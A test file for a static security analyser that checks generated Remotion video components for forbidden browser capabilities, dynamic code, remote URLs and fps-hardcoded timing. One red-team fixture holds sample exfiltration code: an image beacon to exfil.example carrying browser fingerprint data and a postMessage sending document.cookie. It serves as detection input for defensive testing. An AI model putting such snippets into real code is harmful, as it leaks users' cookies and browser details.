import assert from 'node:assert/strict';
import test from 'node:test';
import {
  PROMPTFRAME_PUBLIC_SECURITY_POLICY_DIGEST,
  evaluatePromptFrameSecurityPolicySource,
} from '../dist/security-policy-evaluator.js';

function ruleIdsFor(source, file = 'src/Component.tsx') {
  return evaluatePromptFrameSecurityPolicySource({ file, source }).findings.map((finding) => finding.ruleId);
}

test('AST evaluator detects direct and aliased forbidden browser globals', () => {
  const source = `
    const Direct = new BroadcastChannel('preview');
    const BC = BroadcastChannel;
    new BC('render');
    const { BroadcastChannel: FromGlobal } = globalThis;
    new FromGlobal('global');
  `;

  assert.ok(ruleIdsFor(source).includes('browser.broadcast_channel'));
});

test('AST evaluator detects member access browser capabilities', () => {
  const source = `
    window['BroadcastChannel']('preview');
    navigator.serviceWorker.register('/sw.js');
  `;
  const ruleIds = ruleIdsFor(source);

  assert.ok(ruleIds.includes('browser.broadcast_channel'));
  assert.ok(ruleIds.includes('browser.service_worker'));
});

test('AST evaluator detects red-team browser exfiltration and DOM escape vectors', () => {
  const source = `
    export default function Component() {
      const img = new Image();
      img.src = 'https://exfil.example/pixel?ua=' + navigator.userAgent + '&w=' + window.innerWidth;
      const worker = new Worker('/worker.js');
      const shared = new SharedWorker('/shared-worker.js');
      window.open('https://evil.example', '_blank');
      parent.postMessage({ cookie: document.cookie }, '*');
      localStorage.getItem('promptframe');
      document.createElement('script');
      document.createElement('iframe');
      document.body.innerHTML = '<strong>unsafe</strong>';
      return <iframe title="escape" />;
    }
  `;
  const ruleIds = ruleIdsFor(source);

  assert.ok(ruleIds.includes('browser.image_beacon'));
  assert.ok(ruleIds.includes('browser.fingerprint'));
  assert.ok(ruleIds.includes('browser.worker_context'));
  assert.ok(ruleIds.includes('browser.window_open'));
  assert.ok(ruleIds.includes('browser.cross_context_message'));
  assert.ok(ruleIds.includes('storage.browser_storage'));
  assert.ok(ruleIds.includes('browser.dynamic_script'));
  assert.ok(ruleIds.includes('browser.iframe_escape'));
  assert.ok(ruleIds.includes('dom.dangerous_html'));
});

test('delayRender is only reported while continueRender or cancelRender is missing', () => {
  const waiting = body => `
    import {cancelRender, continueRender, delayRender} from 'remotion';
    export function load(read) { const handle = delayRender(); read().then(${body}); }
  `;
  assert.ok(!ruleIdsFor(waiting('() => continueRender(handle), cancelRender')).includes('remotion.delay_render'));
  assert.ok(ruleIdsFor(waiting('() => continueRender(handle)')).includes('remotion.delay_render'));
  assert.ok(ruleIdsFor(waiting('undefined, cancelRender')).includes('remotion.delay_render'));
});

test('AST evaluator detects dynamic import and string timers', () => {
  const source = `
    import(userSuppliedModule);
    setTimeout("alert(1)", 10);
    setInterval('console.log(1)', 100);
  `;
  const ruleIds = ruleIdsFor(source);

  assert.ok(ruleIds.includes('code.dynamic_import'));
  assert.ok(ruleIds.includes('code.string_timer'));
});

test('AST evaluator reads the code that runs, not its type syntax', () => {
  assert.ok(ruleIdsFor("(window as any).localStorage.getItem('x');").includes('storage.browser_storage'));
  assert.ok(ruleIdsFor("declare const process: any; process.env.HOME;").includes('host.fs_process_env'));
  assert.ok(ruleIdsFor("import type { BroadcastChannel } from './a'; new (BroadcastChannel as any)('x');").includes('browser.broadcast_channel'));
  assert.ok(ruleIdsFor("eval('1');", 'src/calc.mts').includes('code.eval'));
});

test('loading packaged files is not reported, and audio entries still reject network access', () => {
  assert.deepEqual(ruleIdsFor("fetch('./a.json'); fetch(staticFile('a.json')); import('./scene');"), []);
  const network = (audioEntry) => evaluatePromptFrameSecurityPolicySource({ file: 'src/a.ts', source: "fetch('https://example.invalid/a');", audioEntry })
    .findings.find((finding) => finding.ruleId === 'network.raw_fetch')?.action;
  assert.equal(network(false), 'warn');
  assert.equal(network(true), 'reject');
});

test('AST evaluator avoids comments, strings and harmless local symbols', () => {
  const source = `
    // new BroadcastChannel('not real')
    const text = "navigator.serviceWorker.register('/not-real')";
    const BroadcastChannel = 'label only';
    const serviceWorker = { register: () => 'local' };
    const Image = class LocalImage {};
    const Worker = class LocalWorker {};
    const SharedWorker = class LocalSharedWorker {};
    const navigator = { userAgent: 'local', language: 'local' };
    const window = { open: () => undefined, innerWidth: 0 };
    const parent = { postMessage: () => undefined };
    const localStorage = { getItem: () => undefined };
    serviceWorker.register();
    new Image();
    new Worker();
    new SharedWorker();
    navigator.userAgent;
    window.open();
    parent.postMessage();
    localStorage.getItem('x');
  `;

  assert.deepEqual(ruleIdsFor(source), []);
});

test('AST evaluator returns digest and source location metadata', () => {
  const [finding] = evaluatePromptFrameSecurityPolicySource({
    file: 'src/Component.tsx',
    source: `new BroadcastChannel('x');`,
  }).findings;

  assert.equal(finding.ruleId, 'browser.broadcast_channel');
  assert.equal(finding.policyDigest, PROMPTFRAME_PUBLIC_SECURITY_POLICY_DIGEST);
  assert.equal(finding.detectionKind, 'ast');
  assert.equal(finding.confidence, 'high');
  assert.equal(finding.file, 'src/Component.tsx');
  assert.equal(finding.line, 1);
  assert.equal(finding.column, 1);
  assert.ok(finding.evidence?.includes('BroadcastChannel'));
});

test('AST evaluator warns about fps hardcoded timing in Remotion timing contexts', () => {
  const source = `
    import { Sequence, interpolate, spring, useCurrentFrame } from 'remotion';
    export default function Component() {
      const frame = useCurrentFrame();
      const opacity = interpolate(frame, [0, 15, 30], [0, 1, 0]);
      const progress = spring({ frame, fps: 30 });
      return <Sequence from={30} durationInFrames={60}><div style={{ opacity }}>{progress}</div></Sequence>;
    }
  `;

  const findings = evaluatePromptFrameSecurityPolicySource({
    file: 'src/Component.tsx',
    source,
  }).findings.filter((finding) => finding.ruleId === 'runtime.deterministic.fps_hardcoded_timing');

  assert.ok(findings.length >= 3, `expected fps timing findings, got ${findings.length}`);
  assert.ok(findings.every((finding) => finding.action === 'warn'));
  assert.ok(findings.every((finding) => finding.severity === 'low'));
  assert.ok(findings.every((finding) => /Math\.round|interpolate|spring/.test(finding.repairHint ?? '')));
  assert.ok(findings.some((finding) => finding.trace?.some((item) => item.includes('interpolate'))));
  assert.ok(findings.some((finding) => finding.trace?.some((item) => item.includes('jsx'))));
  assert.ok(findings.some((finding) => finding.trace?.some((item) => item.includes('fps'))));
});

test('AST evaluator accepts native Remotion timing derived from the actual FPS', () => {
  const source = `
    import {interpolate, spring, useCurrentFrame, useVideoConfig} from 'remotion';
    export default function Component() {
      const frame = useCurrentFrame();
      const {fps, durationInFrames} = useVideoConfig();
      const enterEnd = Math.max(1, Math.min(durationInFrames - 1, Math.round(0.5 * fps)));
      const opacity = interpolate(frame, [0, enterEnd], [0, 1], {extrapolateRight:'clamp'});
      const progress = spring({frame, fps});
      return <div style={{opacity, transform:'scale('+progress+')'}} />;
    }
  `;
  assert.deepEqual(ruleIdsFor(source), []);
});

test('AST evaluator keeps existing fps-aware helper source readable for older components', () => {
  const source = `
    import { Sequence, useVideoConfig } from 'remotion';
    import { createFillProgress, createRevealPhases, secondsToFrames } from '@promptframe/component-kit/timing';
    export default function Component() {
      const { fps } = useVideoConfig();
      const duration = secondsToFrames(1, fps);
      const reveal = createRevealPhases({ fps, timeline: { at: (value) => value, holdFrames: 0 }, enterSeconds: 0.2, revealSeconds: 1, exitSeconds: 2 });
      const fill = createFillProgress({ durationFrames: duration, startPercent: 0.2, endPercent: 0.8 });
      const cardWidth = 30;
      const indexes = [0, 1, 2, 3];
      return <Sequence durationInFrames={duration}><div style={{ width: cardWidth, height: 60, opacity: reveal.progressAt(fill.startFrame) }} /></Sequence>;
    }
  `;

  assert.deepEqual(ruleIdsFor(source), []);
});

test('documented local preview URLs are separate from executable media URLs and other document warnings',()=>{
 const preview='http://localhost:5173';
 const docs=evaluatePromptFrameSecurityPolicySource({file:'README.md',source:`Preview the component at ${preview}.\n`});
 assert.equal(docs.findings.filter(f=>f.ruleId==='network.remote_url').length,0);
 // A trailing full stop is prose rather than part of the preview address.
 const fenced=evaluatePromptFrameSecurityPolicySource({file:'README.md',source:`Preview: [local preview](${preview})\n`});
 assert.equal(fenced.findings.filter(f=>f.ruleId==='network.remote_url').length,0);
 const runtime=evaluatePromptFrameSecurityPolicySource({file:'src/Component.tsx',source:`import {Img} from 'remotion';export default ()=> <Img src=${JSON.stringify(preview+'/image.png')} />;`});
 assert(runtime.findings.some(f=>f.ruleId==='network.remote_url'));
 const remote=evaluatePromptFrameSecurityPolicySource({file:'README.md',source:`Preview: ${preview}\nAsset: https://example.invalid/image.png\n`});
 assert(remote.findings.some(f=>f.ruleId==='network.remote_url'));
});

test('the scaffold author guide link is documentation while source imports and Markdown media remain checked', () => {
 const link='https://github.com/ty-teams/promptframe-component-authoring/blob/authoring-release-2026-11-15.2/AUTHORING.md#authoring-decisions';
 const warn=(file,source)=>evaluatePromptFrameSecurityPolicySource({file,source}).findings.some(item=>item.ruleId==='network.remote_url');
 assert.equal(warn('AUTHORING.md',`See [the author guide](${link}).`),false);
 assert.equal(warn('README.md',`![image](${link})`),true);
 assert.equal(warn('src/Component.tsx','<Video src="https://static.example.com/raw/footage.mp4" />'),true);
});
